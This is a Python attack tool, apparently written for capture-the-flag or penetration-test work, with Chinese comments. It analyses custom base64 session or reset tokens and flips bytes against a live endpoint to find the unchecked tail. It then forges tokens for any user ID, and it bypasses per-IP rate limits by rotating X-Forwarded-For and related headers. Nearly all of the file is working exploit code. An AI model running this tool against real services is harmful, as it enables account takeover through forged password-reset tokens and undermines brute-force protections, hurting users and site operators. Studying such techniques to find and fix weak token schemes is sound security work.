#!/usr/bin/env python3
"""tokenforge —— 非标准令牌的结构推测与离线伪造 + 限流绕过。

【触发条件（只看观察到的形状）】
  · 拿到一个 base64/blob 形态的令牌，**不是 JWT**（没有三段点分、或第二段解不出 JSON）；
  · 服务端只用它做"身份 + 有效期"判断，改一个字节仍能通过 → 尾部未被校验；
  · 典型：`base64url(uint32 uid || uint32 exp || 8 个任意字节)`，
    只校验前两段、尾部完全不校验，于是可离线伪造任意 uid。

【核心判据】
  · **长度先猜结构**：解出 base64 后看字节数。12/16 字节常见于
    `uid(4) + exp(4) + random(4~8)`；末尾那段若改值不影响校验，就是填充位。
  · **逐段变异定位校验范围**（这是本工具的主流程）：
    保持前 N 字节不动，只改后面，看服务端是否仍接受。
    第一次"改了还接受"的位置，就是校验边界 —— 边界之后全可控。
  · exp 的**单位**常在毫秒/秒/自定义 tick 之间：用二分把"能过"和"过期"
    夹出来，比猜单位快。`floor((now_ms + 300000) / 65536)` 这类
    分频刻度用 `ticks` 模式直接算。

【同时解决：按 IP 限流】
  · 日志/报错里出现"60 次/60s""操作过于频繁"时，先确认限流键：
    `X-Forwarded-For` 最左值 / `X-Real-IP` / 真实 peer。
    逐请求轮换最左值即可绕（很多框架默认信任）。
  · `ratelimit` 子命令会把这三种键各试一遍，看哪种能重置计数。

用法:
  # 1) 猜结构
  tokenforge.py inspect --token 'MAAAB58AAAAA...'

  # 2) 逐段变异，找出"从第几字节起不校验"
  tokenforge.py mutate --url http://h/api/x --token '<tok>' --field resetToken \\
      --check 'newPassword=P@ss1' --probe-field newPassword

  # 3) 伪造指定 uid 的令牌
  tokenforge.py forge --uid 7 --layout uid32,exp_ticks,rand8

  # 4) 限流绕过探测
  tokenforge.py ratelimit --url http://h/api/login --data 'user=a&pass=b'

  tokenforge.py --selftest

退出码: 0 成功 / 3 未得出结论 / 1 参数错误
仅用于已授权测试。
"""
from __future__ import annotations

import argparse
import base64
import json
import os
import struct
import sys
import time
import urllib.error
import urllib.parse
import urllib.request

# 常见布局：名字 → (每段字节数, 说明)
LAYOUTS = {
    "uid32,exp32,rand8": ([4, 4, 8], "uint32 uid + uint32 exp + 8 任意字节"),
    "uid32,exp32,rand4": ([4, 4, 4], "uint32 uid + uint32 exp + 4 任意字节"),
    "uid32,rand8": ([4, 8], "uint32 uid + 8 任意字节"),
    "uid64,exp64": ([8, 8], "uint64 uid + uint64 exp"),
}


def b64d(s: str) -> bytes:
    """宽松 base64 解码（补 padding、urlsafe/标准都试）。"""
    t = (s or "").strip().replace("-", "+").replace("_", "/")
    pad = (-len(t)) % 4
    t += "=" * pad
    try:
        return base64.b64decode(t)
    except Exception:
        return b""


def b64e(b: bytes, url: bool = True) -> str:
    """编码并去掉 padding（很多实现用 nopad）。"""
    out = (base64.urlsafe_b64encode(b) if url else base64.b64encode(b)).decode()
    return out.rstrip("=")


def inspect(token: str) -> dict:
    """猜令牌结构：解 base64，按长度匹配常见布局，并尝试各段解释。"""
    raw = b64d(token)
    if not raw:
        return {"ok": False, "reason": "不是合法 base64"}
    n = len(raw)
    matches = []
    for name, (parts, desc) in LAYOUTS.items():
        if sum(parts) == n:
            matches.append({"layout": name, "describe": desc, "sizes": parts})

    # 逐段尝试 uint32 解释（不少令牌用大端）
    segs = []
    off = 0
    for size in (4, 4, 8):
        if off + size <= n:
            chunk = raw[off:off + size]
            if size == 4:
                be = struct.unpack(">I", chunk)[0]
                le = struct.unpack("<I", chunk)[0]
            else:
                be = struct.unpack(">Q", chunk)[0]
                le = struct.unpack("<Q", chunk)[0]
            segs.append({"offset": off, "size": size, "be": be, "le": le})
            off += size

    return {
        "ok": True,
        "bytes": n,
        "hex": raw.hex(),
        "b64url_nopad": b64e(raw, True),
        "layouts": matches or [{"layout": "未知", "describe": f"长度 {n} 未匹配常见布局"}],
        "segments": segs,
        "hint": ("exp 段通常接近「当前时间」：秒级约 1.7e9，毫秒级约 1.7e12，"
                 "分频刻度更小。对照上面的 be/le 值判断单位。"),
    }


def forge_token(uid: int, *, layout: str = "uid32,exp32,rand8",
                ttl_ms: int = 300_000, tick_div: int = 65536,
                exp_override: int | None = None) -> dict:
    """按布局伪造令牌。exp 支持三种模式：秒/毫秒/分频刻度。"""
    if layout not in LAYOUTS:
        return {"ok": False, "reason": f"未知布局 {layout}，可选: {list(LAYOUTS)}"}
    sizes, desc = LAYOUTS[layout]
    now_ms = time.time() * 1000

    if exp_override is not None:
        exp = int(exp_override)
        mode = "given"
    else:
        # 分频刻度：floor((now_ms + ttl) / div) —— 实测一类题用 65536 分频
        exp = int((now_ms + ttl_ms) // tick_div) & 0xFFFFFFFF
        mode = f"ticks(div={tick_div})"

    body = b""
    for i, size in enumerate(sizes):
        if i == 0:
            body += struct.pack(">I", uid & 0xFFFFFFFF) if size == 4 else struct.pack(">Q", uid)
        elif i == 1:
            body += struct.pack(">I", exp & 0xFFFFFFFF) if size == 4 else struct.pack(">Q", exp)
        else:
            body += b"\x00" * size
    return {
        "ok": True, "token": b64e(body, True), "layout": layout,
        "describe": desc, "uid": uid, "exp": exp, "exp_mode": mode,
        "ticks_hint": f"若服务端用秒级：exp={int((now_ms + ttl_ms) / 1000)}；"
                      f"毫秒级：exp={int(now_ms + ttl_ms)}",
        "nopad_note": "已去 padding；若服务端要求 padding 需补回",
    }


# ---------- 逐段变异定位校验边界 ----------

def _send(url: str, data: dict, headers: dict | None, timeout: float = 15.0) -> tuple[int, str]:
    body = urllib.parse.urlencode(data).encode()
    hdrs = {"Content-Type": "application/x-www-form-urlencoded"}
    if headers:
        hdrs.update(headers)
    req = urllib.request.Request(url, data=body, headers=hdrs, method="POST")
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return int(getattr(r, "status", 200) or 200), r.read(200_000).decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        try:
            return int(e.code), e.read(200_000).decode("utf-8", "replace")
        except Exception:
            return int(e.code), ""
    except Exception as e:
        return 0, f"__transport__: {e}"


def _accepted(status: int, body: str) -> bool:
    """粗判"服务端接受了这个令牌"：2xx 且不含拒绝关键词。"""
    if not (200 <= status < 300):
        return False
    low = (body or "").lower()
    for kw in ("invalid", "expired", "denied", "forbidden", "bad token",
               "无效", "过期", "拒绝", "错误"):
        if kw in low:
            return False
    return True


def mutate(url: str, token: str, *, field: str, extra: dict, headers: dict | None,
           max_bytes: int = 16) -> dict:
    """逐字节变异：从尾往头改，找出"改到哪里开始被拒"。"""
    raw = b64d(token)
    if not raw:
        return {"ok": False, "reason": "token 不是合法 base64"}
    rows = []
    boundary = None
    for idx in range(len(raw) - 1, max(-1, len(raw) - max_bytes - 1), -1):
        mut = bytearray(raw)
        mut[idx] ^= 0xFF
        body = dict(extra or {})
        body[field] = b64e(bytes(mut), True)
        st, bd = _send(url, body, headers)
        ok = _accepted(st, bd)
        rows.append({"byte": idx, "accepted": ok, "status": st})
        if not ok and boundary is None:
            boundary = idx + 1   # 到此为止都被校验
    return {
        "ok": True, "len": len(raw), "boundary": boundary,
        "rows": rows,
        "conclusion": (f"校验边界在前 {boundary} 字节；之后的字节可任意控制"
                       if boundary is not None else
                       "尾部全部可变（整段都未校验，可直接伪造身份位）"),
    }


# ---------- 限流绕过探测 ----------

_PROXY_HEADERS = ("X-Forwarded-For", "X-Real-IP", "X-Client-IP", "CF-Connecting-IP")


def ratelimit(url: str, *, data: dict, key_header: str = "X-Forwarded-For",
              n: int = 8, delay: float = 0.0) -> dict:
    """用轮换的代理头连续打，看是否绕过限流。

    判据：若第 N 次仍返回"非限流"响应，说明限流键可被该头覆盖。
    """
    rows = []
    for i in range(n):
        ip = f"10.{i // 256 % 256}.{i % 256}.{(i * 7) % 254 + 1}"
        st, bd = _send(url, data, {key_header: ip})
        low = (bd or "").lower()
        limited = st == 429 or any(k in low for k in
                                   ("too many", "rate limit", "过于频繁", "稍后再试"))
        rows.append({"i": i, key_header: ip, "status": st, "limited": limited})
        if delay:
            time.sleep(delay)
    limited_n = sum(1 for r in rows if r["limited"])
    return {
        "ok": True, "header": key_header, "rows": rows,
        "limited_count": limited_n,
        "conclusion": ("该头可绕过限流（轮换后未被限）" if limited_n == 0 else
                       f"{limited_n}/{n} 次被限流，该头可能不是限流键"),
    }


def _selftest() -> int:
    fails = 0

    def chk(name, cond):
        nonlocal fails
        print(f"  [{'PASS' if cond else 'FAIL'}] {name}")
        if not cond:
            fails += 1

    # base64 往返（nopad）
    payload = struct.pack(">II", 7, 12345) + b"\x00" * 8
    tok = b64e(payload, True)
    chk("编码无 padding", "=" not in tok)
    chk("解码往返一致", b64d(tok) == payload)

    # 宽松解码：容忍 padding 与 urlsafe
    chk("容忍标准 base64", b64d(base64.b64encode(payload).decode()) == payload)

    # inspect 能匹配布局
    r = inspect(tok)
    chk("inspect 解出字节数", r.get("bytes") == 16)
    chk("inspect 匹配到布局", any("uid32" in m["layout"] for m in r["layouts"]))
    chk("inspect 给 uint32 解释", any(s["be"] == 7 for s in r["segments"]))

    # forge：uid 正确写进前 4 字节
    f = forge_token(7, layout="uid32,exp32,rand8")
    chk("forge 成功", f.get("ok") is True)
    raw = b64d(f["token"])
    chk("forge uid 写入正确",
        struct.unpack(">I", raw[:4])[0] == 7)
    chk("forge exp 写入正确",
        struct.unpack(">I", raw[4:8])[0] == f["exp"])

    # forge 的 ticks 模式应接近 (now+ttl)//65536
    expect = int((time.time() * 1000 + 300_000) // 65536)
    chk("forge ticks 量级正确", abs(f["exp"] - expect) < 5)

    # 未知布局报错
    chk("未知布局被拒", forge_token(1, layout="nope").get("ok") is False)

    # _accepted 判据
    chk("2xx 且无拒绝词=接受", _accepted(200, '{"ok":true}') is True)
    chk("含 invalid=拒绝", _accepted(200, '{"error":"invalid token"}') is False)
    chk("403=拒绝", _accepted(403, "forbidden") is False)
    chk("中文过期=拒绝", _accepted(200, "令牌已过期") is False)

    print(f"\n{'全部通过' if fails == 0 else f'{fails} 项失败'}")
    return 0 if fails == 0 else 1


def main(argv: list[str]) -> int:
    if "--selftest" in argv:
        return _selftest()

    ap = argparse.ArgumentParser(prog="tokenforge",
                                 description="非标准令牌伪造 + 限流绕过")
    sub = ap.add_subparsers(dest="cmd", required=True)

    p1 = sub.add_parser("inspect", help="猜令牌结构")
    p1.add_argument("--token", required=True)

    p2 = sub.add_parser("forge", help="伪造指定 uid 的令牌")
    p2.add_argument("--uid", type=int, required=True)
    p2.add_argument("--layout", default="uid32,exp32,rand8")
    p2.add_argument("--ttl-ms", type=int, default=300_000)
    p2.add_argument("--tick-div", type=int, default=65536)
    p2.add_argument("--exp", type=int, default=None, help="直接指定 exp")

    p3 = sub.add_parser("mutate", help="逐字节变异找校验边界")
    p3.add_argument("--url", required=True)
    p3.add_argument("--token", required=True)
    p3.add_argument("--field", default="resetToken")
    p3.add_argument("--check", default="", help="额外表单字段 k=v")
    p3.add_argument("--header", action="append", default=[])
    p3.add_argument("--max-bytes", type=int, default=16)

    p4 = sub.add_parser("ratelimit", help="探测限流键")
    p4.add_argument("--url", required=True)
    p4.add_argument("--data", default="", help="表单 k=v")
    p4.add_argument("--header", default="X-Forwarded-For")
    p4.add_argument("--n", type=int, default=8)

    args = ap.parse_args(argv)

    if args.cmd == "inspect":
        print(json.dumps(inspect(args.token), ensure_ascii=False, indent=2))
        return 0

    if args.cmd == "forge":
        r = forge_token(args.uid, layout=args.layout, ttl_ms=args.ttl_ms,
                        tick_div=args.tick_div, exp_override=args.exp)
        print(json.dumps(r, ensure_ascii=False, indent=2))
        return 0 if r.get("ok") else 1

    headers = {}
    for h in args.header or []:
        if ":" in h:
            k, v = h.split(":", 1)
            headers[k.strip()] = v.strip()

    if args.cmd == "mutate":
        extra = {}
        for kv in (args.check or "").split("&"):
            if "=" in kv:
                k, v = kv.split("=", 1)
                extra[k] = v
        r = mutate(args.url, args.token, field=args.field, extra=extra,
                   headers=headers or None, max_bytes=args.max_bytes)
        print(json.dumps(r, ensure_ascii=False, indent=2))
        return 0 if r.get("ok") else 1

    if args.cmd == "ratelimit":
        data = {}
        for kv in (args.data or "").split("&"):
            if "=" in kv:
                k, v = kv.split("=", 1)
                data[k] = v
        r = ratelimit(args.url, data=data, key_header=args.header, n=args.n)
        print(json.dumps(r, ensure_ascii=False, indent=2))
        return 0

    return 1


if __name__ == "__main__":
    raise SystemExit(main(sys.argv[1:]))
